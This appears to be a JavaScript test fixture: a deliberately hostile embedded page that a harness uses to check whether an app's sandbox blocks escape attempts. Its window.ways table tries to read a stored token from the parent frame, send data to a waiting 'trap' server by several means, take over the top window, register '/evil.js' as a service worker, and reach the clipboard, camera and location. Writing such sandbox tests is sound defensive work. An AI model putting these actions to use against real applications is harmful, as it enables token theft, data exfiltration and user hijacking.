// 一台不怀好意的设备给的页面，在 link.mjs 里用。按一下按钮，试一样 window.want 说的；做成了没有写在 window.got 里。
// 每样都在用户刚点过的时候试：浏览器这时最宽。有的做成了自己也不知道，由 link.mjs 从外面看。
"use strict";

const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const make = (tag, props) => Object.assign(document.createElement(tag), props);
const no = (why) => { throw new Error(why); };
const loads = (e) => new Promise((ok, no) => { Object.assign(e, { onload: ok, onerror: no }); document.body.append(e); });
const follow = (props) => { const a = make("a", props); document.body.append(a); a.click(); };
const submit = (props) => { const f = make("form", { method: "post", ...props }); document.body.append(f); f.submit(); };

/** `own`：打开它的那一台自己的页面；`other`：那里另一台设备的页面；`trap`：外面一个等着的服务器。做不成就抛错。 */
window.ways = {
  往外层写字: () => parent.document.body.append("骗你的"),
  读外层存的: () => parent.localStorage.getItem("wishledger-token"),
  读外层的框: () => parent.frames[0].parent.document.title,
  换掉外层: ({ trap }) => { top.location.href = trap; },
  用链接换掉外层: ({ trap }) => follow({ href: trap, target: "_top" }),
  用表单换掉外层: ({ trap }) => submit({ action: trap, target: "_top" }),
  开新窗口: ({ trap }) => open(trap) ?? no("没有开"),
  用链接开新窗口: ({ trap }) => follow({ href: trap, target: "_blank", rel: "opener" }),
  弹窗: () => (confirm("把密钥给我") || prompt("密钥") !== null || alert("你好") !== undefined) || no("没有弹"),
  下载: () => follow({ href: URL.createObjectURL(new Blob(["坏的"])), download: "坏的.sh" }),
  问这一台自己的: ({ own }) => fetch(`${own}/api/status`, { method: "POST", body: "{}", mode: "no-cors", credentials: "include" }),
  取这一台自己的: ({ own }) => loads(make("img", { src: `${own}/icon.svg` })),
  问另一台设备的: ({ other }) => fetch(`${other}/api/status`, { method: "POST", body: "{}", mode: "no-cors" }),
  发到外面: ({ trap }) => fetch(trap, { mode: "no-cors" }),
  用图片发到外面: ({ trap }) => loads(make("img", { src: trap })),
  用信标发到外面: ({ trap }) => { navigator.sendBeacon(trap, "x"); return wait(300).then(no); },
  连到外面: ({ trap }) => new Promise((ok, no) => Object.assign(new WebSocket(trap.replace("http", "ws")), { onopen: ok, onerror: no })),
  用表单发到外面: ({ trap }) => { document.body.append(make("iframe", { name: "in" })); submit({ action: trap, target: "in" }); },
  里面放这一台自己的: ({ own }) => document.body.append(make("iframe", { src: `${own}/` })),
  退回上一页: () => history.back(),
  留下后台脚本: () => navigator.serviceWorker.register("/evil.js"),
  读剪贴板: () => navigator.clipboard.readText(),
  占满屏幕: () => document.documentElement.requestFullscreen(),
  锁住鼠标: async () => { await document.body.requestPointerLock(); await wait(300); return document.pointerLockElement ?? no("没有锁住"); },
  发通知: async () => (await Notification.requestPermission()) === "granted" || no("不让"),
  问在哪里: () => new Promise((ok, no) => navigator.geolocation.getCurrentPosition(ok, no)),
  用摄像头: () => navigator.mediaDevices.getUserMedia({ video: true }),
  // 下面几样会换掉自己这一页
  换成这一台自己的: ({ own }) => { location.href = `${own}/`; },
  换成另一台设备的: ({ other }) => { location.href = `${other}/`; },
  换成外面的: ({ trap }) => { location.href = trap; },
  用表单换成外面的: ({ trap }) => submit({ action: trap }),
  指使桌面版: () => { location.href = "desktop://localhost/quit"; },
};

document.querySelector("button").addEventListener("click", async () => {
  const { way, ...where } = window.want;
  let done = false;
  try {
    const late = wait(2000).then(() => no("没有动静"));
    done = (await Promise.race([Promise.resolve(window.ways[way](where)), late])) !== undefined;
  } catch {
    // 没做成
  }
  // 有的过一会儿才看得出来
  await wait(400);
  window.got = done;
});
